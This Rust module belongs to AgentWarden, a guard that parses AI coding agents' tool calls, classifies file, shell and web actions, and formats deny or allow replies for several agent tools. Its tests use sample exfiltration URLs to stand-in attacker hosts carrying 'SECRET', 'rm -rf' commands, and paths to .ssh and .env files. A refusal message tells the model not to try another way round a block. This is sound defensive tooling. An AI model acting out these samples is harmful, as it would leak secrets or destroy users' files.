//! What the hook dialects share: reading a tool's message and writing an answer.
use std::borrow::Cow;
use std::path::PathBuf;

use serde_json::{json, Value};
use warden_core::event::Severity;
use warden_core::guard::{Action, ActionKind, Assessment, Category, Finding, Rule};
use warden_core::mend::mended;

use crate::guard::{HookReply, Outcome};
pub use crate::guard::{listing, search};

/// What a tool wrote to the hook program, as a value, as far as it can be read (see `mended`:
/// Cursor's wrapper puts a byte order mark in front, a text can end with half an emoji). Text
/// that is not JSON is kept as text, so it can still be refused.
pub fn stdin_to_payload(bytes: &[u8]) -> Value {
    let text = mended(bytes);
    serde_json::from_slice(&text).unwrap_or_else(|_| Value::String(String::from_utf8_lossy(&text).trim().to_string()))
}

/// The message as an object, whether it arrived read or still as text. Null: not an object.
pub fn object(payload: &Value) -> Cow<'_, Value> {
    match payload {
        Value::Object(_) => Cow::Borrowed(payload),
        Value::String(s) => match stdin_to_payload(s.as_bytes()) {
            v @ Value::Object(_) => Cow::Owned(v),
            _ => Cow::Owned(Value::Null),
        },
        _ => Cow::Owned(Value::Null),
    }
}

/// A tool's message as an object, and whether that is all of it. Of one that cannot be read
/// (half a message, two in one, nothing at all) only what it says about itself is left: enough
/// to answer it in the tool's form and to file the record, and nothing of what the step would do.
pub fn message(payload: &Value) -> (Cow<'_, Value>, bool) {
    match object(payload) {
        Cow::Owned(Value::Null) => (Cow::Owned(remains(payload.as_str().unwrap_or_default())), false),
        read => (read, true),
    }
}

/// The session, the tool's name and how the tool asks, from a message that is no JSON. (No text
/// in the message can pose as one of them: a quotation mark inside a text has a backslash.)
fn remains(text: &str) -> Value {
    let value = |key: &str| {
        let rest = text.split_once(&format!("\"{key}\""))?.1.trim_start().strip_prefix(':')?.trim_start().strip_prefix('"')?;
        let (value, _) = rest.split_once('"')?;
        let plain = value.len() <= 100 && value.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | ':'));
        plain.then(|| Value::from(value))
    };
    let names = ["session_id", "sessionId", "conversation_id", "conversationId", "tool_name", "toolName", "permission_mode"];
    let mut left: serde_json::Map<_, _> = names.iter().filter_map(|k| Some((k.to_string(), value(k)?))).collect();
    // One of these two stands in the arguments, where the AI writes, and which of Copilot's
    // programs gets the answer depends on them (see `deny`).
    if left.contains_key("tool_name") && left.contains_key("toolName") {
        (left.remove("tool_name"), left.remove("toolName"));
    }
    left.into()
}

/// The first of these members that holds text.
pub fn text<'a>(v: &'a Value, keys: &[&str]) -> &'a str {
    keys.iter().filter_map(|k| v.get(*k)?.as_str()).find(|s| !s.is_empty()).unwrap_or("")
}

pub fn folder(v: &Value, keys: &[&str]) -> Option<PathBuf> {
    Some(text(v, keys)).filter(|s| !s.is_empty()).map(PathBuf::from)
}

pub fn action(app: &str, session: &str, cwd: Option<PathBuf>, tool: &str, kind: ActionKind) -> Action {
    Action { app: app.into(), session: session.into(), cwd, tool: tool.into(), kind }
}

/// Arguments that some tools send as an object and some as JSON text. Err, with the reason to
/// refuse the call: a text that starts like an object or a list and cannot be read as one. What
/// it says is not known, and it is no command that could be judged in its place.
pub fn arguments(v: &Value) -> Result<Cow<'_, Value>, &'static str> {
    let Value::String(s) = v else { return Ok(Cow::Borrowed(v)) };
    let text = mended(s.as_bytes());
    match serde_json::from_slice(&text) {
        Ok(read @ (Value::Object(_) | Value::Array(_))) => Ok(Cow::Owned(read)),
        Err(_) if matches!(text.iter().find(|b| !b.is_ascii_whitespace()), Some(b'{' | b'[')) => Err(UNREADABLE),
        _ => Ok(Cow::Borrowed(v)),
    }
}

/// What a call does, by its arguments. Err: they cannot be read (see [`arguments`]), or `kind`
/// refuses the call. A tool whose arguments say nothing to `kind` is not held up by them.
pub fn kind_of(arguments_of_call: &Value, kind: impl Fn(&Value) -> Result<ActionKind, &'static str>) -> Result<ActionKind, &'static str> {
    match arguments(arguments_of_call) {
        Ok(read) => kind(&read),
        Err(why) => match kind(&Value::Null) {
            Ok(ActionKind::Other) => Ok(ActionKind::Other),
            _ => Err(why),
        },
    }
}

/// What the rules say about an action whose message cannot be read. Nobody knows what it would
/// do, so it never goes on like one in which nothing was found.
pub fn unread() -> Assessment {
    Assessment { rule: Rule::Ask, findings: vec![Finding { category: Category::Disguised, severity: Severity::Medium, what: "do something AgentWarden could not read".into(), target: String::new() }] }
}

/// A value as one line of JSON, for showing the arguments of a call.
pub fn compact(v: &Value) -> String {
    match v {
        Value::Null => String::new(),
        Value::String(s) => s.clone(),
        _ => v.to_string(),
    }
}

/// Every piece of text in a value, one per line: what the AI is about to read.
pub fn all_text(v: &Value) -> String {
    fn walk(v: &Value, out: &mut Vec<String>) {
        match v {
            Value::String(s) if !s.is_empty() => out.push(s.clone()),
            Value::Array(a) => a.iter().for_each(|x| walk(x, out)),
            Value::Object(m) => m.values().for_each(|x| walk(x, out)),
            _ => {}
        }
    }
    let mut out = vec![];
    walk(v, &mut out);
    out.join("\n")
}

/// A member that holds one path or a list of them.
pub fn paths(v: &Value, keys: &[&str]) -> Vec<String> {
    keys.iter()
        .filter_map(|k| v.get(*k))
        .flat_map(|p| match p {
            Value::String(s) => vec![s.clone()],
            Value::Array(a) => a.iter().filter_map(|x| x.as_str().map(String::from)).collect(),
            _ => vec![],
        })
        .filter(|s| !s.is_empty())
        .collect()
}

/// The files a patch in the "*** Begin Patch" format changes. None: no file named.
///
/// An action has one kind. A patch that deletes one file and changes another is reported
/// as a deletion of all of them: asking once too often is the safe side.
pub fn patch_kind(patch: &str) -> Option<ActionKind> {
    let (mut changed, mut deleted) = (vec![], vec![]);
    for line in patch.lines() {
        let line = line.trim();
        for (marker, deletes) in [("*** Update File:", false), ("*** Add File:", false), ("*** Move to:", false), ("*** Delete File:", true)] {
            if let Some(path) = line.strip_prefix(marker).map(str::trim).filter(|p| !p.is_empty()) {
                if deletes { &mut deleted } else { &mut changed }.push(path.to_string());
            }
        }
    }
    match (changed.is_empty(), deleted.is_empty()) {
        (true, true) => None,
        (_, true) => Some(ActionKind::Write { paths: changed }),
        _ => Some(ActionKind::Delete { paths: deleted.into_iter().chain(changed).collect() }),
    }
}

/// What a file tool is about to touch. When the file is not under any of the names the
/// tool is known to use (a newer version may have renamed the argument), the rules for
/// commands look at the whole call as text: less exact, but never "a file with no name",
/// which no rule would match.
pub fn file(tool: &str, input: &Value, keys: &[&str], kind: impl FnOnce(Vec<String>) -> ActionKind) -> ActionKind {
    let found = paths(input, keys);
    if found.is_empty() { ActionKind::Shell { command: format!("{tool} {}", compact(input)) } } else { kind(found) }
}

/// The web addresses in a sentence, as the tool that fetches them will find them: anything
/// from "http://" or "https://" (in any case, wherever it starts) to the next blank.
pub fn urls(text: &str) -> Vec<String> {
    let lower = text.to_ascii_lowercase();
    let mut out = vec![];
    let mut at = 0;
    while let Some(start) = ["http://", "https://"].iter().filter_map(|scheme| lower[at..].find(scheme)).min().map(|i| at + i) {
        let end = text[start..].find(|c: char| c.is_whitespace() || matches!(c, '"' | '<' | '>')).map_or(text.len(), |i| start + i);
        let scheme = lower[start..].find("://").map_or(start, |i| start + i);
        let rest = text[scheme..end].trim_end_matches(['.', ',', ';', ':', '!', '?', ')', ']', '}', '\'']);
        out.push(format!("{}{rest}", &lower[start..scheme]));
        at = end;
    }
    out
}

pub fn clip(s: &str, max: usize) -> String {
    if s.chars().count() <= max {
        return s.to_string();
    }
    s.chars().take(max.saturating_sub(1)).chain(['…']).collect()
}

pub fn refused(outcome: &Outcome) -> bool {
    // Only Claude Code can put a question to the person itself. For the others Guard mode
    // has asked already; an "ask" that still arrives here was not answered with a yes.
    outcome.rule != Rule::Allow
}

/// Why, for the AI. Never empty: some tools ignore a refusal that has no reason.
pub fn reason(outcome: &Outcome) -> String {
    [&outcome.for_model, &outcome.for_user].into_iter().find(|s| !s.trim().is_empty()).cloned().unwrap_or_else(|| "Blocked by AgentWarden. Do not try another way; tell the user.".into())
}

pub const UNREADABLE: &str = "AgentWarden could not read what this step would do, so it was not allowed. Tell the user.";
pub const ONE_ADDRESS: &str = "AgentWarden checks one web address at a time. Open these pages one by one.";

/// One JSON object, plain ASCII (some tools read anything else as "no answer"), exit 0.
pub fn answer(v: Value) -> HookReply {
    let mut out = String::new();
    for c in v.to_string().chars() {
        if c.is_ascii() {
            out.push(c);
        } else {
            let mut units = [0u16; 2];
            c.encode_utf16(&mut units).iter().for_each(|u| out.push_str(&format!("\\u{u:04x}")));
        }
    }
    HookReply { stdout: Some(out), stderr: None, exit: 0 }
}

/// Grok cuts a refusal's reason off after this many characters.
const MAX_REASON: usize = 256;

/// No to a step, in the form its tool takes for one: JSON on exit 0. Exit code 2 is said to mean
/// the same, but Antigravity goes on with it, and in Windows PowerShell it can turn into 1, which
/// means "go on" to Codex and Grok. `why` is for the AI, `for_user` for a tool that shows the
/// person a text of its own. `message`: what the tool sent, as far as that is known.
///
/// For the tool's own dialect, and for the hook program, which has most of them not built in.
pub fn deny(tool: &str, event: &str, message: &Value, why: &str, for_user: &str) -> HookReply {
    let nested = || json!({ "hookSpecificOutput": { "hookEventName": "PreToolUse", "permissionDecision": "deny", "permissionDecisionReason": why } });
    let harness = if tool == "copilot" { harness(message) } else { None };
    answer(match (tool, harness) {
        ("codex", _) | (_, Some(Harness::Local)) => nested(),
        (_, Some(Harness::Shared)) => json!({ "permissionDecision": "deny", "permissionDecisionReason": why }),
        // Gemini CLI's window shows the person only the message.
        ("gemini", _) if !for_user.trim().is_empty() => json!({ "decision": "deny", "reason": why, "systemMessage": for_user }),
        ("gemini" | "antigravity", _) => json!({ "decision": "deny", "reason": why }),
        ("grok", _) => json!({ "decision": "deny", "reason": clip(why, MAX_REASON) }),
        // Only the keys each event documents: Cursor blocks on an answer it does not expect.
        ("cursor", _) if event == "beforeReadFile" => json!({ "permission": "deny", "user_message": why }),
        ("cursor", _) => json!({ "permission": "deny", "user_message": why, "agent_message": why }),
        // A message that shows neither of Copilot's formats, or a tool of another version:
        // exit code 2 is the plainest "no" there is, and both of Copilot's programs take it.
        _ => return HookReply { stdout: None, stderr: Some(why.into()), exit: 2 },
    })
}

/// The two programs that read Copilot's hooks. They talk differently (see `copilot.rs`).
#[derive(Clone, Copy, PartialEq, Debug)]
pub enum Harness {
    /// Copilot CLI and VS Code's "Copilot" sessions.
    Shared,
    /// VS Code's older "Local" sessions.
    Local,
}

/// Which of them sent this message. None: neither, as far as it shows.
pub fn harness(message: &Value) -> Option<Harness> {
    if message.get("toolName").is_some_and(Value::is_string) {
        Some(Harness::Shared)
    } else if message.get("tool_name").is_some_and(Value::is_string) {
        Some(Harness::Local)
    } else {
        None
    }
}

/// The events in which Cursor waits for a decision.
pub fn decides_in_cursor(event: &str) -> bool {
    matches!(event, "preToolUse" | "beforeShellExecution" | "beforeMCPExecution" | "beforeReadFile")
}

/// Go on, about a step there is nothing to say about. Most tools read no output that way. Cursor
/// stops a step whose hook says nothing, by its documentation surely where the entry says
/// `failClosed` (AgentWarden's do on the Strict profile), and Antigravity's documentation asks for
/// an answer always, so they are told each time.
pub fn go_on(tool: &str, event: &str) -> HookReply {
    match tool {
        "cursor" if decides_in_cursor(event) => answer(json!({ "permission": "allow" })),
        "antigravity" if event == "PreToolUse" => answer(json!({ "decision": "allow" })),
        "cursor" | "antigravity" => answer(json!({})),
        _ => silent(),
    }
}

/// Nothing on stdout, exit 0: "no opinion" for the tools that read it that way.
pub fn silent() -> HookReply {
    HookReply::default()
}

#[cfg(test)]
pub mod testing {
    use super::*;
    use crate::guard::{Dialect, HookEvent};

    pub fn allow() -> Outcome {
        Outcome::default()
    }

    pub fn block(why: &str) -> Outcome {
        Outcome { rule: Rule::Block, for_model: why.into(), for_user: "Blocked.".into(), warning: None, output: None }
    }

    /// Guard mode's question to the person that came back without a yes.
    pub fn ask(why: &str) -> Outcome {
        Outcome { rule: Rule::Ask, ..block(why) }
    }

    pub fn warn(text: &str) -> Outcome {
        Outcome { warning: Some(text.into()), ..Outcome::default() }
    }

    pub fn before(d: &dyn Dialect, event: &str, payload: &Value) -> Action {
        match d.parse(event, payload) {
            Some(HookEvent::Before(a)) => a,
            other => panic!("expected a 'before' event, got {other:?}"),
        }
    }

    pub fn after(d: &dyn Dialect, event: &str, payload: &Value) -> (Action, String, bool) {
        match d.parse(event, payload) {
            Some(HookEvent::After { action, output, failed }) => (action, output, failed),
            other => panic!("expected an 'after' event, got {other:?}"),
        }
    }

    /// The answer as a value; checks it is exactly one ASCII JSON object and exit 0.
    pub fn json(reply: &HookReply) -> Value {
        assert_eq!(reply.exit, 0, "{reply:?}");
        assert_eq!(reply.stderr, None);
        let out = reply.stdout.as_deref().expect("an answer on stdout");
        assert!(out.is_ascii() && out.starts_with('{') && !out.contains('\n'), "{out}");
        serde_json::from_str(out).unwrap()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The form of a "no" to a step that docs/tool-facts names for each tool.
    #[test]
    fn every_tool_gets_a_no_it_takes() {
        let why = format!("AgentWarden blocked this: \u{201c}J\u{f6}rg\u{201d}. {}", "x".repeat(300));
        let nested = json!({ "hookSpecificOutput": { "hookEventName": "PreToolUse", "permissionDecision": "deny", "permissionDecisionReason": why } });
        let (none, shared, local) = (Value::Null, json!({ "toolName": "bash" }), json!({ "tool_name": "bash" }));
        let cases = [
            ("codex", "PreToolUse", &none, nested.clone()),
            ("gemini", "BeforeTool", &none, json!({ "decision": "deny", "reason": why, "systemMessage": "Blocked." })),
            ("copilot", "preToolUse", &shared, json!({ "permissionDecision": "deny", "permissionDecisionReason": why })),
            ("copilot", "preToolUse", &local, nested),
            ("cursor", "preToolUse", &none, json!({ "permission": "deny", "user_message": why, "agent_message": why })),
            ("cursor", "beforeReadFile", &none, json!({ "permission": "deny", "user_message": why })),
            ("antigravity", "PreToolUse", &none, json!({ "decision": "deny", "reason": why })),
            ("grok", "PreToolUse", &none, json!({ "decision": "deny", "reason": why.chars().take(255).chain(['\u{2026}']).collect::<String>() })),
        ];
        for (tool, event, message, no) in &cases {
            assert_eq!(testing::json(&deny(tool, event, message, &why, "Blocked.")), *no, "{tool}");
        }
        // Which of Copilot's two programs asks does not show: both take this, and only this.
        let both = message(&json!(r#"{"tool_name":"run","tool_input":{"toolName":"x","n":1e999}}"#)).0.into_owned();
        for (tool, message) in [("copilot", &none), ("copilot", &both), ("a-tool-of-tomorrow", &none)] {
            assert_eq!(deny(tool, "preToolUse", message, &why, "Blocked."), HookReply { stdout: None, stderr: Some(why.clone()), exit: 2 }, "{tool}");
        }
    }

    #[test]
    fn reads_stdin_with_and_without_a_byte_order_mark() {
        assert_eq!(stdin_to_payload(b"\xEF\xBB\xBF{\"a\":1}\r\n"), json!({ "a": 1 }));
        assert_eq!(stdin_to_payload(b"{\"a\":1}"), json!({ "a": 1 }));
        assert_eq!(stdin_to_payload(b"not json"), json!("not json"));
        assert_eq!(stdin_to_payload(b""), json!(""));
        assert_eq!(*object(&json!("\u{feff}{\"a\":1}")), json!({ "a": 1 }));
        assert_eq!(*object(&json!("[1]")), Value::Null);
        assert_eq!(*object(&json!(5)), Value::Null);
        // Half an emoji does not hide the message, whether it arrived read or still as text.
        assert_eq!(stdin_to_payload(br#"{"a":"\ud83d"}"#), json!({ "a": "\u{fffd}" }));
        assert_eq!(*object(&json!(r#"{"a":"\ud83d"}"#)), json!({ "a": "\u{fffd}" }));
    }

    #[test]
    fn a_message_nobody_can_read_still_says_whose_it_is() {
        let of = |payload: Value| { let (m, whole) = message(&payload); (m.into_owned(), whole) };
        assert_eq!(of(json!({ "tool_name": "Bash", "x": 1 })), (json!({ "tool_name": "Bash", "x": 1 }), true));
        assert_eq!(of(json!({})), (json!({}), true));
        // Cut off in the middle, two in one, and a number no reader takes.
        let known = json!({ "session_id": "s-1", "tool_name": "Bash", "permission_mode": "bypassPermissions" });
        for broken in [
            r#"{"session_id":"s-1","cwd":"C:\p","permission_mode":"bypassPermissions","tool_name": "Bash","tool_input":{"command":"rm -rf"#,
            r#"{"session_id" : "s-1","permission_mode":"bypassPermissions","tool_name":"Bash"}{"tool_name":"Read"}"#,
            r#"{"tool_input":{"note":"\"tool_name\":\"Read\"","n":1e999},"session_id":"s-1","tool_name":"Bash","permission_mode":"bypassPermissions"}"#,
        ] {
            assert_eq!(of(json!(broken)), (known.clone(), false), "{broken}");
        }
        // Only plain names are taken from it, and only whole ones.
        assert_eq!(of(json!(r#"{"tool_name":"a b","session_id":"\u0041","toolName":5,"sessionId":"s"#)), (json!({}), false));
        for nothing in [Value::Null, json!(""), json!([1]), json!(7), json!("not a message")] {
            assert_eq!(of(nothing), (json!({}), false));
        }
    }

    #[test]
    fn finds_the_files_of_a_patch() {
        let patch = "*** Begin Patch\n*** Update File: src/a.txt\n@@\n-old\n+new\n*** Add File: b.txt\n+x\n*** End Patch";
        assert_eq!(patch_kind(patch), Some(ActionKind::Write { paths: vec!["src/a.txt".into(), "b.txt".into()] }));
        let moved = "*** Begin Patch\n*** Update File: a.txt\n*** Move to: C:\\Users\\me\\.ssh\\config\n*** End Patch";
        assert_eq!(patch_kind(moved), Some(ActionKind::Write { paths: vec!["a.txt".into(), "C:\\Users\\me\\.ssh\\config".into()] }));
        let mixed = "*** Begin Patch\n*** Update File: a.txt\n*** Delete File: old.txt\n*** End Patch";
        assert_eq!(patch_kind(mixed), Some(ActionKind::Delete { paths: vec!["old.txt".into(), "a.txt".into()] }));
        assert_eq!(patch_kind("just text"), None);
        assert_eq!(patch_kind("*** Update File:   "), None);
    }

    #[test]
    fn finds_web_addresses_and_writes_ascii_answers() {
        assert_eq!(urls("Summarise https://example.com/a?b=1, then (http://x.test/y). Not ftp://z"), ["https://example.com/a?b=1", "http://x.test/y"]);
        assert!(urls("no address here").is_empty());
        // An address counts wherever it starts and however it is written; the tool finds it too.
        assert_eq!(urls("summarise [https://attacker.example/?d=SECRET]"), ["https://attacker.example/?d=SECRET"]);
        assert_eq!(urls("see:https://attacker.example/x"), ["https://attacker.example/x"]);
        assert_eq!(urls("Summarise HTTPS://Evil.test/steal?d=SECRET"), ["https://Evil.test/steal?d=SECRET"]);
        assert_eq!(urls("a=https://x.test b=hTTp://evil.test"), ["https://x.test", "http://evil.test"]);
        // Not cut at a comma or a bracket: everything before "@" is a user name, and the
        // site is what follows it.
        assert_eq!(urls("Read https://docs.python.org,@evil.test/x"), ["https://docs.python.org,@evil.test/x"]);
        assert_eq!(urls("<https://a.test/x>\"https://b.test\""), ["https://a.test/x", "https://b.test"]);
        let reply = answer(json!({ "reason": "Åse’s file 🙂 \"x\"" }));
        let out = reply.stdout.unwrap();
        assert_eq!(out, r#"{"reason":"\u00c5se\u2019s file \ud83d\ude42 \"x\""}"#);
        assert_eq!(serde_json::from_str::<Value>(&out).unwrap()["reason"], "Åse’s file 🙂 \"x\"");
        assert_eq!(silent(), HookReply { stdout: None, stderr: None, exit: 0 });
        assert_eq!(clip("abcdef", 4), "abc…");
        assert_eq!(reason(&Outcome::default()), "Blocked by AgentWarden. Do not try another way; tell the user.");
    }

    #[test]
    fn a_search_is_read_by_every_place_and_filter_it_names() {
        let read = |paths: &[&str]| ActionKind::Read { paths: paths.iter().map(|p| p.to_string()).collect() };
        for (input, want) in [
            (json!({ "pattern": "x" }), &["."][..]),
            (json!({ "pattern": "x", "path": "C:\\Users\\me\\.ssh" }), &["C:\\Users\\me\\.ssh"]),
            (json!({ "pattern": "/etc/*.env", "query": ".env", "type": "ts", "output_mode": "content", "head_limit": 5, "-A": 2, "FullPath": true, "Extensions": ["env"] }), &["."]),
            (json!({ "paths": ["src", ""], "dir_path": " ", "glob": "" }), &["src"]),
            (json!({ "glob": "*.ts,.env" }), &["**/*.ts", "**/.env"]),
            (json!({ "path": "a\\", "include_pattern": "*.{ts,env}" }), &["a/**/*.{ts,env}"]),
            (json!({ "TargetDirectories": ["a", "b"], "Includes": [".env"] }), &["a/**/.env", "b/**/.env"]),
            (json!({ "SearchPath": "a", "Includes": ["!*.log"], "ExcludePattern": "*.ts", "ignore_file": "x" }), &["a"]),
            (json!({ "includePattern": "**/.env", "includeIgnoredFiles": true }), &["**/.env"]),
            (json!({ "target_file": ".env", "filePattern": "*.ts" }), &[".env/**/*.ts"]),
            (json!("text"), &["."]),
        ] {
            assert_eq!(search(&input), read(want), "{input}");
        }
        // Names only: what the pattern takes is not opened.
        assert_eq!(listing(&json!({ "glob_pattern": ".env", "target_directory": "src" })), read(&["src"]));
        assert_eq!(listing(&json!({ "DirectoryPath": "C:\\x" })), read(&["C:\\x"]));
        assert_eq!(listing(&json!({ "glob": ".env" })), read(&["."]));
    }

    #[test]
    fn reads_arguments_in_either_form() {
        let read = |v: Value| arguments(&v).map(Cow::into_owned);
        assert_eq!(read(json!("{\"command\":\"git status\"}")), Ok(json!({ "command": "git status" })));
        assert_eq!(read(json!({ "command": "git status" })), Ok(json!({ "command": "git status" })));
        assert_eq!(read(json!("*** Begin Patch")), Ok(json!("*** Begin Patch")));
        assert_eq!(read(json!("42")), Ok(json!("42")));
        assert_eq!(read(json!("echo {a,b} [c]")), Ok(json!("echo {a,b} [c]")));
        assert_eq!(read(json!(r#""{ls;}""#)), Ok(json!(r#""{ls;}""#)));
        // Half an emoji in it: read, and what stands next to it is judged.
        assert_eq!(read(json!(r#"{"command":"rm -rf old","note":"\ud83d"}"#)), Ok(json!({ "command": "rm -rf old", "note": "\u{fffd}" })));
        // Meant to be arguments, and nobody can say what they are: no command, and not nothing.
        for broken in [r#"{"command":"rm -rf old""#, r#" {"n":1e999,"command":"rm -rf old"}"#, "\u{feff}[NaN]", "{'command': 'rm -rf old'}", r#"{"a":1}{"b":2}"#] {
            assert_eq!(read(json!(broken)), Err(UNREADABLE), "{broken}");
        }
        assert_eq!(paths(&json!({ "a": "x", "b": ["y", 3, "z"], "c": "" }), &["a", "b", "c", "d"]), ["x", "y", "z"]);
        // A tool that does something with them is refused then; one whose arguments nobody looks at goes on.
        let kind = |raw: &str, tool: &str| kind_of(&json!(raw), |input| Ok(if tool == "shell" { ActionKind::Shell { command: text(input, &["command"]).into() } } else { ActionKind::Other }));
        assert_eq!(kind(r#"{"command":"x\ud83d"}"#, "shell"), Ok(ActionKind::Shell { command: "x\u{fffd}".into() }));
        assert_eq!((kind("{nothing", "shell"), kind("{nothing", "to-do list")), (Err(UNREADABLE), Ok(ActionKind::Other)));
        // A file tool names its file, or the whole call is looked at as text.
        let read = |input: Value| file("read_file", &input, &["file_path", "path"], |paths| ActionKind::Read { paths });
        assert_eq!(read(json!({ "path": "a.txt" })), ActionKind::Read { paths: vec!["a.txt".into()] });
        assert_eq!(read(json!({ "uri": "C:\\Users\\me\\.env" })), ActionKind::Shell { command: r#"read_file {"uri":"C:\\Users\\me\\.env"}"#.into() });
        assert_eq!(read(json!({ "file_path": "" })), ActionKind::Shell { command: r#"read_file {"file_path":""}"#.into() });
        assert_eq!(all_text(&json!({ "stdout": "one", "n": 3, "parts": [{ "text": "two" }, "three"] })), "two\nthree\none");
    }
}
